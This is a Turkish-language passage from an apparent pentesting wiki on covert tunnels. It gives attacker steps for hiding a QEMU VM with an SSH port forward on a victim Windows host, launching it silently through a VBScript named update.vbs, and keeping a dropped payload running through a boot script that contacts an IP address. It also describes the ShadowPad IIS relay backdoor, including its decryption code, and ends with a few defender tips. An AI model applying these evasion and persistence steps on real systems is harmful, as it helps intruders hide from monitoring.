QEMU kullanıcı modu ağı, sanal ağ için root veya yönetici ayrıcalığı gerektirmez ve `-netdev user,hostfwd=...` TCP, UDP, veya UNIX bağlantılarını ana makineden konuk sisteme yönlendirir.<sup>[[51]](#references)</sup> TrustedSec, ana makine odaklı EDR'nin konuk sistemdeki etkinliği gözden kaçırabileceği bir olayda Tiny Core QEMU sanal makinesini ve denenmiş bir ters SSH tünelini belgeledi.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Kısa tek satırlık komut

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Yukarıdaki komut, 256 MiB konuk belleği ve qcow2 disk görüntüsüyle bir **Tiny Core Linux** konuğu başlatır; disk görüntüsü RAM içi bir disk değildir.
• Windows ana makinesindeki **2222/tcp** bağlantı noktası, konuk sistem içindeki **22/tcp** bağlantı noktasına şeffaf biçimde yönlendirilir.  
• Saldırganın bakış açısından hedef yalnızca 2222 numaralı bağlantı noktasını sunar; bu porta ulaşan tüm paketler sanal makinede çalışan SSH sunucusu tarafından işlenir.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>VBScript üzerinden gizlice başlatma

TrustedSec, yukarıda anılan olayda VBS tarafından başlatılan QEMU işlemlerini ve Tiny Core görüntülerini gözlemledi.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Komut dosyasını `cscript.exe //B update.vbs` ile çalıştırmak pencereyi gizli tutar.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Konuk sistem içinde kalıcılık

Anılan olayda, durumsuz Tiny Core konuğunda `/opt/bootlocal.sh` ve `/opt/filetool.lst` aracılığıyla kalıcılık sağlandığı açıklanıyor:<sup>[[1]](#references)</sup>

1. Yükü `/opt/123.out` konumuna bırakın  
2. Şunu `/opt/bootlocal.sh` dosyasına ekleyin:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Yükün kapanışta `mydata.tgz` içine paketlenmesi için `home/tc` ve `opt` yollarını `/opt/filetool.lst` dosyasına ekleyin.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Telemetriyle ilgili hususlar

• Ana makinede QEMU işlemi, qcow2 görüntüsü ve ana makineye yönlendirilen tüm dinleyiciler görünür olmaya devam eder.
• Yalnızca ana makinede yapılan süreç taramaları konuk sistem süreçlerini incelemeyebilir; ancak sanallaştırmanın kaçınmayı garanti ettiği söylenemez. Ağ, QEMU ve görüntü telemetrisi yine de bunu açığa çıkarabilir.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Defender için ipuçları

• Kullanıcının yazabildiği konumlarda bulunan **beklenmeyen QEMU/VirtualBox/KVM ikili dosyaları** için uyarı oluşturun.  
• `qemu-system*.exe` kaynaklı giden bağlantıları engelleyin.  
• QEMU başlatıldıktan hemen sonra bağlanan az rastlanan dinleme bağlantı noktalarını (2222, 10022, …) araştırın.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>`HttpAddUrl` üzerinden IIS/HTTP.sys aktarma düğümleri (ShadowPad)

Check Point, ShadowPad'in IIS modülünün, `HttpAddUrl` aracılığıyla URL öneklerine bağlanarak ele geçirilmiş çevre web sunucularını arka kapı ve aktarma düğümlerine dönüştürdüğünü açıklıyor.<sup>[[3]](#references)</sup>

Aynı raporda varsayılanlar, joker karakterli dinleyiciler, paket şifre çözme, aktarma kuyrukları ve aşağıda özetlenen hata ayıklama telemetrisi ayrıntılı olarak açıklanıyor.<sup>[[3]](#references)</sup>

* **Yapılandırma varsayılanları** – modülün JSON yapılandırmasında değerler belirtilmemişse makul görünen IIS varsayılanlarına geri döner (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Böylece IIS, zararsız trafiğe doğru markalamayla yanıt verir.
* **Joker karakterli yakalama** – operatörler URL öneklerinin noktalı virgülle ayrılmış bir listesini sağlar (ana makine ve yol bileşenlerinde joker karakterler bulunabilir). Modül her girdi için `HttpAddUrl` çağrısı yapar; böylece HTTP.sys eşleşen istekleri kötü amaçlı işleyiciye yönlendirir, eşleşmeyen istekler ise normal IIS davranışına döner.
* **Şifrelenmiş ilk paket** – isteğin gövdesindeki ilk iki bayt, özel bir 32 bit PRNG için tohum değerini taşır. Protokol ayrıştırılmadan önce sonraki tüm baytlar oluşturulan anahtar akışıyla XOR işlemine tabi tutulur:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Aktarma orkestrasyonu** – modül iki listeyi yönetir: “sunucular” (üst akış düğümleri) ve “istemciler” (alt akış implantları). Yaklaşık 30 saniye içinde sinyal gelmezse kayıtlar listeden çıkarılır. Her iki liste de boş değilse, ilk sağlıklı sunucuyu ilk sağlıklı istemciyle eşleştirir ve taraflardan biri bağlantıyı kapatana kadar soketleri arasında baytları doğrudan aktarır.
* **Hata ayıklama telemetrisi** – isteğe bağlı günlük kaydı, her eşleştirme için kaynak IP adresini, hedef IP adresini ve aktarılan toplam bayt miktarını kaydeder. Araştırmacılar, birden fazla kurbana yayılan ShadowPad ağını yeniden oluşturmak için bu izlerden yararlandı.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>İncelenecek diğer araçlar

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Gölgelerde Saklanmak: QEMU Sanallaştırması Üzerinden Gizli Tüneller](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – ToolShell'den Önce: Storm-2603'ün Önceki Fidye Yazılımı Operasyonlarını İnceleme](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Ink Dragon'un İç Yüzü: Gizli Bir Saldırı Operasyonunun Aktarma Ağını ve İç İşleyişini Ortaya Çıkarma](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM README dosyası](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap Başvuru Kılavuzu: Güvenlik Duvarı/IDS Kısıtlamalarını Aşma](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh kılavuzu](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config kılavuzu](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6 sürüm notları](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle README dosyası](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Metasploit'te pivot oluşturma](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxy modülü belgeleri](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Metasploit autoroute modülü belgeleri](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS vekil sunucusu](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: Ters Port Yönlendirme](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg README dosyası](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel README dosyası](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng Hızlı Başlangıç](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng Dinleyicileri](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng Yerel Ana Bilgisayar](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README'si](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat kılavuzu](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink kılavuzu](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY komut satırı seçenekleri](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh interface portproxy komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README'si](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifier belgeleri](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier Proxy Yönlendirme Kuralları](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7 kılavuzu](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README'si](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README'si](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng Benioku](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Alan Adları - Uygulama ve Belirtim](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng Benioku dosyası](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok Aracı Komut Satırı Arayüzü](https://ngrok.com/docs/agent/cli)
- [40] [ngrok Web İnceleme Arayüzü](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok sanal ana bilgisayarları](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok Agent Yapılandırması v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnel'a genel bakış](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnel kaynak parametreleri](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnel kurulumu](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnel yapılandırma dosyası](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnel çalıştırma parametreleri](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp kavramları](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH Tünel Ağ Geçidi](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU ağ belgeleri](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel README dosyası](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScale kaynak kodu deposu](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: BOF-PE'den CDN önünde çalışan bir Tailnet](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLI komutları](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer ve tünelleme](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux arka kapısı, herkese açık STUN altyapısını kötüye kullanıyor](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - NAT için Oturum Geçiş Yardımcı Programları (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Tek Noktaya Yayın UDP için NAT Davranış Gereksinimleri](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat README dosyası](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine kötü amaçlı yazılımı, ağ algılamasından kaçmak için Tailscale’in tailcat’ini kullanıyor](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack README dosyası](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil yapılandırması: eşlere bağlanma](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil SSS: anonimlik ve eş bağlantıları](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: Yggdrasil destekli MythicRatatoskr arka kapısı](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - Parlayan Her Şey Altın Değildir](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
